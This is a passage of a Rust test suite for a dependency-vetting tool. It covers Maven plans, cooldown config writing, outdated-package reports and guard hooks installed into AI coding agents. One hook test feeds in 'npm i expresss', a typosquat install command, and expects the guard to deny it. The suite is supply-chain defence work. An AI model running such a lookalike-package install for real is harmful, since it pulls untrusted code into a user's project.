                r#"<groupId>com.example</groupId><artifactId>lib</artifactId><version>1.2.3</version>"#,
            ),
        ),
    );
    let registry = MockRegistry::start(routes);

    let pom = directory.path().join("pom.xml");
    let output = registry
        .command()
        .args(["plan", "maven", pom.to_str().unwrap(), "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["root"], "com.example:local-app@0.1.0");
    assert_eq!(value["nodes"][1]["name"], "com.example:lib");
    assert_eq!(value["nodes"][1]["version"], "1.2.3");
}

#[test]
fn security_and_readme_name_the_update_check_opt_outs() {
    let security = include_str!("../SECURITY.md");
    let readme = include_str!("../README.md");
    for document in [security, readme] {
        for variable in ["DEPVET_NO_UPDATE_CHECK", "NO_UPDATE_NOTIFIER"] {
            assert!(document.contains(variable), "missing {variable}");
        }
    }
    assert!(
        security.contains("api.github.com"),
        "SECURITY.md must name the update host"
    );
    assert!(
        security.contains("24 hours"),
        "SECURITY.md must state the hint cache window"
    );
}

#[test]
fn maven_plan_refuses_an_oversized_fetched_pom() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("pom.xml"),
        maven_pom(
            r#"<groupId>com.example</groupId><artifactId>app</artifactId><version>1.0.0</version>
            <dependencies><dependency>
              <groupId>com.example</groupId><artifactId>huge</artifactId><version>1.0.0</version>
            </dependency></dependencies>"#,
        ),
    )
    .unwrap();
    let mut routes = HashMap::new();
    routes.insert(
        "/com/example/huge/1.0.0/huge-1.0.0.pom".to_string(),
        (200, " ".repeat(4 * 1024 * 1024 + 1)),
    );
    let registry = MockRegistry::start(routes);

    let pom = directory.path().join("pom.xml");
    let output = registry
        .command()
        .args(["plan", "maven", pom.to_str().unwrap(), "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let unresolved = value["unresolved"].as_array().unwrap();
    assert!(
        unresolved
            .iter()
            .any(|entry| entry["reason"].as_str().unwrap().contains("4 MiB")),
        "{unresolved:?}"
    );
}

/// Overrides a suite-wide mock cannot forward: the release updater owns its own
/// base and its own tests, and pointing it at the mock would hide a regression
/// in `DEPVET_UPDATE_BASE` handling.
const UNMOCKED_BASE_OVERRIDES: &[&str] = &["DEPVET_UPDATE_BASE"];

/// Every `DEPVET_*_BASE` the binary reads must be forwarded to the mock, or a
/// test silently asks the real registry. This walks `src/` so a newly added
/// override cannot be forgotten in the helpers.
fn base_overrides_read_by_src() -> Vec<String> {
    fn walk(directory: &std::path::Path, found: &mut Vec<String>) {
        for entry in std::fs::read_dir(directory).expect("read src") {
            let path = entry.expect("dir entry").path();
            if path.is_dir() {
                walk(&path, found);
            } else if path.extension().is_some_and(|extension| extension == "rs") {
                let source = std::fs::read_to_string(&path).expect("read source");
                for (index, _) in source.match_indices("\"DEPVET_") {
                    let rest = &source[index + 1..];
                    let Some(end) = rest.find('"') else { continue };
                    let name = &rest[..end];
                    if name.ends_with("_BASE") && !found.iter().any(|seen| seen == name) {
                        found.push(name.to_string());
                    }
                }
            }
        }
    }
    let mut found = Vec::new();
    walk(
        &std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src"),
        &mut found,
    );
    found.sort();
    found
}

#[test]
fn every_base_override_read_in_src_is_set_by_the_mock_helpers() {
    let forwarded: Vec<String> = MockRegistry::base_env("http://127.0.0.1:1")
        .into_iter()
        .map(|(key, _)| key.to_string())
        .collect();
    let missing: Vec<String> = base_overrides_read_by_src()
        .into_iter()
        .filter(|name| {
            !forwarded.contains(name) && !UNMOCKED_BASE_OVERRIDES.contains(&name.as_str())
        })
        .collect();
    assert!(
        missing.is_empty(),
        "these overrides are read by src/ but not forwarded to the mock registry: {missing:?}"
    );

    // A developer with a broken bundle on the box must not turn the whole
    // suite into exit 3.
    let mut removed = Vec::new();
    MockRegistry::apply_env("http://127.0.0.1:1", |key, value| {
        if value.is_none() {
            removed.push(key.to_string());
        }
    });
    for name in ["DEPVET_CA_BUNDLE", "SSL_CERT_FILE", "SSL_CERT_DIR"] {
        assert!(
            removed.iter().any(|key| key == name),
            "{name} is inherited by every test invocation"
        );
    }
}

/// A CA bundle that cannot be read is a tool error, not a silent fallback to
/// the bundled roots: trusting the wrong roots is what `DEPVET_CA_BUNDLE`
/// exists to fix.
#[test]
fn unreadable_ca_bundle_is_a_tool_error_not_a_verdict() {
    let directory = tempfile::tempdir().unwrap();
    let bundle = directory.path().join("bundle.pem");
    std::fs::write(&bundle, "no certificate here").unwrap();
    let registry = MockRegistry::start(HashMap::new());
    registry
        .command_with(&[("DEPVET_CA_BUNDLE", bundle.to_str().unwrap())])
        .args(["npm", "chalk@5.3.0"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("DEPVET_CA_BUNDLE"));
}

/// An agent that gets a HIGH verdict needs the next step, not just the verdict.
#[test]
fn mcp_vet_fix_returns_the_exact_pin_command() {
    let package = PackageFixture::clean("advised-pkg");
    let registry = registry_and_osv(
        &[package],
        None,
        200,
        HIGH_ADVISORY,
        Some(("GHSA-test-0001", HIGH_ADVISORY_DETAIL)),
    );
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_fix",
        serde_json::json!({"ecosystem": "npm", "name": "advised-pkg"}),
    );
    let fix = &response["result"]["structuredContent"]["fix"];
    assert_eq!(fix["target_version"], "2.0.0", "{response}");
    let command = fix["command"]
        .as_str()
        .unwrap_or_else(|| panic!("{response}"));
    assert!(
        command.starts_with("npm install advised-pkg@2.0.0"),
        "{command}"
    );
    assert!(command.contains("--ignore-scripts"), "{command}");
    drop(stdin);
    let _ = child.wait();
}

#[test]
fn init_prints_without_writing_anything() {
    let repo = Repo::new();
    let output = dep_vet()
        .current_dir(repo.path())
        .arg("init")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    assert!(text.contains(".depvet.toml"), "{text}");
    assert!(text.contains("AGENTS.md"), "{text}");
    assert!(!repo.path().join(".depvet.toml").exists());
    assert!(!repo.path().join(".github").exists());
}

#[test]
fn init_write_creates_the_files_and_refuses_to_clobber_them() {
    let repo = Repo::new();
    dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write"])
        .assert()
        .code(0);
    let config = repo.path().join(".depvet.toml");
    let workflow = repo.path().join(".github/workflows/dep-vet.yml");
    assert!(config.exists());
    let body = std::fs::read_to_string(&workflow).unwrap();
    assert!(body.contains("dep-vet.yml@v"), "{body}");
    assert!(body.contains("pull_request"), "{body}");

    // A second run must not silently replace a file the user may have edited.
    dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("--force"));

    dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write", "--force"])
        .assert()
        .code(0);
}

#[test]
fn init_keeps_its_own_exit_code() {
    dep_vet()
        .args(["init", "--fail-on", "warn"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("--fail-on"));
}

#[test]
fn init_cooldown_dry_run_writes_nothing_and_prints_all_units() {
    let repo = Repo::new();
    let output = dep_vet()
        .current_dir(repo.path())
        .args(["init", "--cooldown-days", "7"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    for needle in [
        "package-manager cooldown (7 days)",
        "min_release_age_days = 7",
        "min-release-age=7",
        "minimumReleaseAge: 10080",
        "npmMinimalAgeGate: \"7d\"",
        "minimumReleaseAge = 604800",
        "exclude-newer = \"7 days\"",
        "PIP_UPLOADED_PRIOR_TO=P7D",
        "\"minimumReleaseAge\": \"7 days\"",
        "default-days: 7",
    ] {
        assert!(text.contains(needle), "{needle:?} missing:\n{text}");
    }
    for path in [
        ".depvet.toml",
        ".github",
        ".npmrc",
        "pnpm-workspace.yaml",
        ".yarnrc.yml",
        "bunfig.toml",
        "uv.toml",
        "renovate.json",
    ] {
        assert!(
            !repo.path().join(path).exists(),
            "{path} must not exist after a dry run"
        );
    }
}

#[test]
fn init_cooldown_write_creates_absent_files_and_never_clobbers_pm_files() {
    let repo = Repo::new();
    let npmrc = "registry=https://example.invalid/\n";
    repo.write(".npmrc", npmrc);
    let output = dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write", "--cooldown-days", "7"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    assert!(text.contains("already exists; merge manually"), "{text}");
    assert!(text.contains("min-release-age=7"), "{text}");
    assert_eq!(
        std::fs::read_to_string(repo.path().join(".npmrc")).unwrap(),
        npmrc
    );
    assert!(
        std::fs::read_to_string(repo.path().join(".depvet.toml"))
            .unwrap()
            .contains("min_release_age_days = 7")
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join("pnpm-workspace.yaml")).unwrap(),
        "minimumReleaseAge: 10080\n"
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join(".yarnrc.yml")).unwrap(),
        "npmMinimalAgeGate: \"7d\"\n"
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join("bunfig.toml")).unwrap(),
        "[install]\nminimumReleaseAge = 604800\n"
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join("uv.toml")).unwrap(),
        "exclude-newer = \"7 days\"\n"
    );
    let renovate: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(repo.path().join("renovate.json")).unwrap())
            .unwrap();
    assert_eq!(renovate["minimumReleaseAge"], "7 days");
    assert!(!repo.path().join(".github/dependabot.yml").exists());
    assert!(text.contains("PIP_UPLOADED_PRIOR_TO=P7D"), "{text}");
    assert!(text.contains("default-days: 7"), "{text}");

    // A second write without --force still refuses dep-vet's own files.
    repo.write("pnpm-workspace.yaml", "# edited\n");
    dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write", "--cooldown-days", "7"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("--force"));
    assert_eq!(
        std::fs::read_to_string(repo.path().join("pnpm-workspace.yaml")).unwrap(),
        "# edited\n"
    );

    // --force keeps its meaning only for dep-vet's own files.
    let output = dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write", "--force", "--cooldown-days", "7"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    assert!(
        text.contains("=== pnpm-workspace.yaml (already exists; merge manually) ==="),
        "{text}"
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join("pnpm-workspace.yaml")).unwrap(),
        "# edited\n"
    );
    assert_eq!(
        std::fs::read_to_string(repo.path().join(".npmrc")).unwrap(),
        npmrc
    );
}

#[test]
fn init_cooldown_keeps_uv_toml_absent_when_pyproject_exists() {
    let repo = Repo::new();
    let pyproject = "[project]\nname = \"demo\"\n";
    repo.write("pyproject.toml", pyproject);
    let output = dep_vet()
        .current_dir(repo.path())
        .args(["init", "--write", "--cooldown-days", "7"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    assert!(!repo.path().join("uv.toml").exists());
    assert_eq!(
        std::fs::read_to_string(repo.path().join("pyproject.toml")).unwrap(),
        pyproject
    );
    assert!(text.contains("uv.toml is not created"), "{text}");
    assert!(
        text.contains("[tool.uv]\nexclude-newer = \"7 days\""),
        "{text}"
    );
    assert!(repo.path().join("pnpm-workspace.yaml").exists());
}

#[test]
fn init_cooldown_days_out_of_range_is_exit_3() {
    for days in ["0", "366", "abc"] {
        let repo = Repo::new();
        dep_vet()
            .current_dir(repo.path())
            .args(["init", "--write", "--cooldown-days", days])
            .assert()
            .code(3)
            .stderr(predicate::str::contains("--cooldown-days"));
        assert!(!repo.path().join(".depvet.toml").exists());
        assert!(!repo.path().join(".npmrc").exists());
    }
}

/// A packument whose latest tag can differ from the version installed, which
/// `PackageFixture` cannot express. `latest: None` omits the tag entirely.
fn packument_at(
    name: &str,
    version: &str,
    latest: Option<&str>,
    deprecated: Option<&str>,
) -> String {
    let dist_tags = latest
        .map(|latest| format!(r#""dist-tags": {{ "latest": "{latest}" }}, "#))
        .unwrap_or_default();
    let deprecated = deprecated
        .map(|reason| format!(r#","deprecated": "{reason}""#))
        .unwrap_or_default();
    format!(
        r#"{{
            "name": "{name}",
            {dist_tags}
            "maintainers": [{{ "name": "alice" }}],
            "time": {{
                "created": "{created}",
                "modified": "{published}",
                "{version}": "{published}"
            }},
            "versions": {{
                "{version}": {{
                    "scripts": {{}},
                    "license": "MIT",
                    "_npmUser": {{ "name": "alice" }}{deprecated}
                }}
            }}
        }}"#,
        created = days_ago(800),
        published = days_ago(300),
    )
}

#[test]
fn outdated_lists_a_package_behind_its_latest_release() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(&directory, &lockfile_json(&[("old-pkg", "1.0.0")]));
    let mut routes = HashMap::new();
    routes.insert(
        "/old-pkg".to_string(),
        (200, packument_at("old-pkg", "1.0.0", Some("1.2.0"), None)),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["kind"], "outdated");
    assert_eq!(value["packages"][0]["name"], "old-pkg");
    assert_eq!(value["packages"][0]["current"], "1.0.0");
    assert_eq!(value["packages"][0]["latest"], "1.2.0");
    assert_eq!(value["packages"][0]["bump"], "minor");
    assert_eq!(value["packages"][0]["outdated"], true);
    assert_eq!(value["counts"]["outdated"], 1);
    assert_eq!(value["exit_code"], 0);
    // One packument fetch per package: the latest version comes from the same
    // response, never from a second lookup.
    assert_eq!(
        registry
            .requests()
            .iter()
            .filter(|path| *path == "/old-pkg")
            .count(),
        1
    );
}

#[test]
fn outdated_check_exits_one_when_something_is_behind() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(&directory, &lockfile_json(&[("old-pkg", "1.0.0")]));
    let mut routes = HashMap::new();
    routes.insert(
        "/old-pkg".to_string(),
        (200, packument_at("old-pkg", "1.0.0", Some("2.0.0"), None)),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--check"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("major"));
}

#[test]
fn outdated_check_exits_zero_when_the_tree_is_current() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(&directory, &lockfile_json(&[("old-pkg", "1.0.0")]));
    let mut routes = HashMap::new();
    routes.insert(
        "/old-pkg".to_string(),
        (200, packument_at("old-pkg", "1.0.0", Some("1.0.0"), None)),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--check"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("up to date"));
}

#[test]
fn outdated_keeps_the_advisory_fix_separate_from_latest() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(&directory, &lockfile_json(&[("old-pkg", "1.0.0")]));
    let mut routes = HashMap::new();
    routes.insert(
        "/old-pkg".to_string(),
        (200, packument_at("old-pkg", "1.0.0", Some("1.2.0"), None)),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (
            200,
            r#"{"results":[{"vulns":[{"id":"GHSA-old-0001"}]}]}"#.to_string(),
        ),
    );
    routes.insert(
        "/v1/vulns/GHSA-old-0001".to_string(),
        (
            200,
            r#"{
                "id": "GHSA-old-0001",
                "summary": "old package bug",
                "database_specific": { "severity": "HIGH" },
                "affected": [{
                    "package": { "ecosystem": "npm", "name": "old-pkg" },
                    "ranges": [{ "type": "ECOSYSTEM", "events": [{ "introduced": "0" }, { "fixed": "1.0.5" }] }]
                }]
            }"#
            .to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["packages"][0]["latest"], "1.2.0");
    assert_eq!(value["packages"][0]["advisory_fix"], "1.0.5");
    assert_eq!(value["packages"][0]["vulnerable"], true);
    assert_eq!(value["counts"]["vulnerable"], 1);
}

#[test]
fn outdated_sorts_vulnerable_first_and_flags_deprecation() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(
        &directory,
        &lockfile_json(&[("aaa-deprecated", "1.0.0"), ("zzz-vulnerable", "1.0.0")]),
    );
    let mut routes = HashMap::new();
    routes.insert(
        "/aaa-deprecated".to_string(),
        (
            200,
            packument_at(
                "aaa-deprecated",
                "1.0.0",
                Some("1.0.0"),
                Some("use bbb instead"),
            ),
        ),
    );
    routes.insert(
        "/zzz-vulnerable".to_string(),
        (
            200,
            packument_at("zzz-vulnerable", "1.0.0", Some("1.0.0"), None),
        ),
    );
    routes.insert(
        "/v1/querybatch".to_string(),
        (
            200,
            r#"{"results":[{"vulns":[]},{"vulns":[{"id":"GHSA-old-0001"}]}]}"#.to_string(),
        ),
    );
    routes.insert(
        "/v1/vulns/GHSA-old-0001".to_string(),
        (
            200,
            r#"{
                "id": "GHSA-old-0001",
                "summary": "old package bug",
                "database_specific": { "severity": "HIGH" },
                "affected": [{
                    "package": { "ecosystem": "npm", "name": "zzz-vulnerable" },
                    "ranges": [{ "type": "ECOSYSTEM", "events": [{ "introduced": "0" }, { "fixed": "2.0.0" }] }]
                }]
            }"#
            .to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let packages = value["packages"].as_array().unwrap();
    assert_eq!(packages[0]["name"], "zzz-vulnerable", "{value}");
    assert_eq!(packages[1]["name"], "aaa-deprecated", "{value}");
    assert_eq!(packages[1]["deprecated"], "use bbb instead");
}

#[test]
fn outdated_never_reads_a_missing_latest_tag_as_current() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(&directory, &lockfile_json(&[("old-pkg", "1.0.0")]));
    let mut routes = HashMap::new();
    routes.insert(
        "/old-pkg".to_string(),
        (200, packument_at("old-pkg", "1.0.0", None, None)),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--check"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("not checked"));
}

#[test]
fn outdated_exits_three_when_a_package_cannot_be_checked() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(&directory, &lockfile_json(&[("missing-pkg", "1.0.0")]));
    let registry = MockRegistry::start(HashMap::new());

    registry
        .command()
        .current_dir(directory.path())
        .args(["outdated", lock.to_str().unwrap(), "--check"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("could not check"))
        .stdout(predicate::str::contains("missing-pkg"));
}

#[test]
fn outdated_refuses_fail_on_like_the_other_owner_exit_commands() {
    dep_vet()
        .args(["outdated", "package-lock.json", "--fail-on", "high"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("keeps its own exit codes"));
}

#[test]
fn hook_install_cursor_writes_a_fail_closed_shell_hook_and_is_idempotent() {
    let directory = tempfile::tempdir().unwrap();
    let hooks = directory.path().join(".cursor").join("hooks.json");

    let dry = dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "cursor"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let dry = String::from_utf8(dry).unwrap();
    assert!(dry.contains("hook cursor"), "{dry}");
    assert!(!hooks.exists(), "no --write means no file");

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "cursor", "--write"])
        .assert()
        .code(0);
    let body = std::fs::read_to_string(&hooks).unwrap();
    let value: serde_json::Value = serde_json::from_str(&body).unwrap();
    assert_eq!(value["version"], 1);
    let handlers = value["hooks"]["beforeShellExecution"].as_array().unwrap();
    assert_eq!(handlers.len(), 1);
    assert_eq!(handlers[0]["timeout"], 30);
    assert_eq!(
        handlers[0]["failClosed"], true,
        "a crashed guard must block, not silently allow"
    );
    assert!(
        handlers[0]["command"]
            .as_str()
            .unwrap()
            .contains("hook cursor"),
        "{body}"
    );

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "cursor", "--write"])
        .assert()
        .code(0);
    assert_eq!(
        body,
        std::fs::read_to_string(&hooks).unwrap(),
        "second install must be a no-op"
    );
}

#[test]
fn hook_install_cursor_preserves_other_events_and_uninstall_removes_only_ours() {
    let directory = tempfile::tempdir().unwrap();
    let cursor = directory.path().join(".cursor");
    std::fs::create_dir_all(&cursor).unwrap();
    let hooks = cursor.join("hooks.json");
    std::fs::write(
        &hooks,
        r#"{"version":1,"custom":true,"hooks":{"afterFileEdit":[{"command":"fmt.sh"}]}}"#,
    )
    .unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "cursor", "--write"])
        .assert()
        .code(0);
    let value: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&hooks).unwrap()).unwrap();
    assert_eq!(value["custom"], true);
    assert_eq!(value["hooks"]["afterFileEdit"][0]["command"], "fmt.sh");
    assert_eq!(
        value["hooks"]["beforeShellExecution"]
            .as_array()
            .unwrap()
            .len(),
        1
    );

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "uninstall", "cursor", "--write"])
        .assert()
        .code(0);
    let value: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&hooks).unwrap()).unwrap();
    assert_eq!(value["custom"], true);
    assert_eq!(value["version"], 1);
    assert_eq!(value["hooks"]["afterFileEdit"][0]["command"], "fmt.sh");
    assert!(
        value["hooks"].get("beforeShellExecution").is_none(),
        "{value}"
    );
}

#[test]
fn hook_install_cursor_refuses_malformed_config_without_writing() {
    let directory = tempfile::tempdir().unwrap();
    let cursor = directory.path().join(".cursor");
    std::fs::create_dir_all(&cursor).unwrap();
    let hooks = cursor.join("hooks.json");
    std::fs::write(&hooks, "{not json").unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "cursor", "--write"])
        .assert()
        .code(3);
    assert_eq!(std::fs::read_to_string(&hooks).unwrap(), "{not json");
}

#[test]
fn hook_install_codex_merges_pre_tool_use_and_is_idempotent() {
    let directory = tempfile::tempdir().unwrap();
    let hooks = directory.path().join(".codex").join("hooks.json");

    let dry = dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "codex"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let dry = String::from_utf8(dry).unwrap();
    assert!(dry.contains("hook codex"), "{dry}");
    assert!(!hooks.exists(), "no --write means no file");

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "codex", "--write"])
        .assert()
        .code(0);
    let body = std::fs::read_to_string(&hooks).unwrap();
    let value: serde_json::Value = serde_json::from_str(&body).unwrap();
    let groups = value["hooks"]["PreToolUse"].as_array().unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0]["matcher"], "Bash");
    let handlers = groups[0]["hooks"].as_array().unwrap();
    assert_eq!(handlers[0]["type"], "command");
    assert_eq!(handlers[0]["timeout"], 30);
    assert!(
        handlers[0]["command"]
            .as_str()
            .unwrap()
            .contains("hook codex"),
        "{body}"
    );

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "codex", "--write"])
        .assert()
        .code(0);
    assert_eq!(body, std::fs::read_to_string(&hooks).unwrap());
}

#[test]
fn hook_uninstall_codex_removes_only_our_handler() {
    let directory = tempfile::tempdir().unwrap();
    let codex = directory.path().join(".codex");
    std::fs::create_dir_all(&codex).unwrap();
    let hooks = codex.join("hooks.json");
    std::fs::write(
        &hooks,
        r#"{"hooks":{"PreToolUse":[{"matcher":"Edit","hooks":[{"type":"command","command":"fmt"}]}]}}"#,
    )
    .unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "codex", "--write"])
        .assert()
        .code(0);
    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "uninstall", "codex", "--write"])
        .assert()
        .code(0);

    let value: serde_json::Value =
        serde_json::from_str(&std::fs::read_to_string(&hooks).unwrap()).unwrap();
    let groups = value["hooks"]["PreToolUse"].as_array().unwrap();
    assert_eq!(groups.len(), 1);
    assert_eq!(groups[0]["matcher"], "Edit");
}

#[test]
fn hook_install_codex_refuses_malformed_hooks_json() {
    let directory = tempfile::tempdir().unwrap();
    let codex = directory.path().join(".codex");
    std::fs::create_dir_all(&codex).unwrap();
    let hooks = codex.join("hooks.json");
    std::fs::write(&hooks, "[]").unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "codex", "--write"])
        .assert()
        .code(3);
    assert_eq!(std::fs::read_to_string(&hooks).unwrap(), "[]");
}

#[test]
fn hook_install_opencode_writes_a_marked_plugin_and_is_idempotent() {
    let directory = tempfile::tempdir().unwrap();
    let plugin = directory
        .path()
        .join(".opencode")
        .join("plugins")
        .join("dep-vet.ts");

    let dry = dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "opencode"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let dry = String::from_utf8(dry).unwrap();
    assert!(dry.contains("dep-vet.ts"), "{dry}");
    assert!(!plugin.exists(), "no --write means no file");

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "opencode", "--write"])
        .assert()
        .code(0);
    let body = std::fs::read_to_string(&plugin).unwrap();
    assert!(body.starts_with(dep_vet::hook::opencode::MARKER), "{body}");
    assert!(
        body.contains(r#""guard", "--check", "--json", "--stdin""#),
        "{body}"
    );
    assert!(body.contains("execute.before"), "{body}");

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "opencode", "--write"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("up to date"));
    assert_eq!(body, std::fs::read_to_string(&plugin).unwrap());

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "uninstall", "opencode", "--write"])
        .assert()
        .code(0);
    assert!(!plugin.exists(), "uninstall removes our plugin file");
}

#[test]
fn hook_project_install_does_not_need_a_home_directory() {
    let directory = tempfile::tempdir().unwrap();
    dep_vet()
        .current_dir(directory.path())
        .env_remove("HOME")
        .env_remove("USERPROFILE")
        .args(["hook", "install", "claude", "--write"])
        .assert()
        .code(0);
    assert!(directory.path().join(".claude/settings.json").is_file());
}

#[test]
fn hook_user_install_uses_explicit_environment_overrides_before_home() {
    let codex = tempfile::tempdir().unwrap();
    dep_vet()
        .env_remove("HOME")
        .env_remove("USERPROFILE")
        .env("CODEX_HOME", codex.path())
        .args(["hook", "install", "codex", "--user", "--write"])
        .assert()
        .code(0);
    assert!(codex.path().join("hooks.json").is_file());

    let xdg = tempfile::tempdir().unwrap();
    dep_vet()
        .env_remove("HOME")
        .env_remove("USERPROFILE")
        .env("XDG_CONFIG_HOME", xdg.path())
        .args(["hook", "install", "opencode", "--user", "--write"])
        .assert()
        .code(0);
    assert!(xdg.path().join("opencode/plugins/dep-vet.ts").is_file());
}

#[test]
fn hook_install_opencode_refuses_a_plugin_file_it_does_not_own() {
    let directory = tempfile::tempdir().unwrap();
    let plugins = directory.path().join(".opencode").join("plugins");
    std::fs::create_dir_all(&plugins).unwrap();
    let plugin = plugins.join("dep-vet.ts");
    std::fs::write(&plugin, "// the user's own plugin\n").unwrap();

    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "install", "opencode", "--write"])
        .assert()
        .code(3);
    dep_vet()
        .current_dir(directory.path())
        .args(["hook", "uninstall", "opencode", "--write"])
        .assert()
        .code(3);
    assert_eq!(
        std::fs::read_to_string(&plugin).unwrap(),
        "// the user's own plugin\n"
    );
}

#[test]
fn hook_cursor_always_answers_cursor_json() {
    let package = PackageFixture::clean("hook-clean");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .args(["hook", "cursor"])
        .write_stdin(r#"{"command":"npm i hook-clean","cwd":"/repo"}"#)
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["permission"], "allow");

    // Unreadable input must still produce a complete answer: Cursor blocks a
    // permission hook that prints nothing.
    let output = registry
        .command()
        .args(["hook", "cursor"])
        .write_stdin("not json")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["permission"], "allow");
    assert!(
        value["agent_message"]
            .as_str()
            .unwrap()
            .contains("could not")
    );

    let output = registry
        .command()
        .args(["hook", "cursor", "--strict"])
        .write_stdin("not json")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["permission"], "deny");
}

#[test]
fn hook_cursor_denies_a_typosquat() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .args(["hook", "cursor", "--strict"])
        .write_stdin(r#"{"command":"npm i expresss"}"#)
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["permission"], "deny");
    assert!(value["agent_message"].as_str().unwrap().contains("dep-vet"));
}

#[test]
fn hook_codex_keeps_the_pre_tool_use_shape_and_never_emits_an_unsupported_ask() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .args(["hook", "codex"])
        .write_stdin(hook_input("npm i expresss"))
        .assert()
        .code(0)
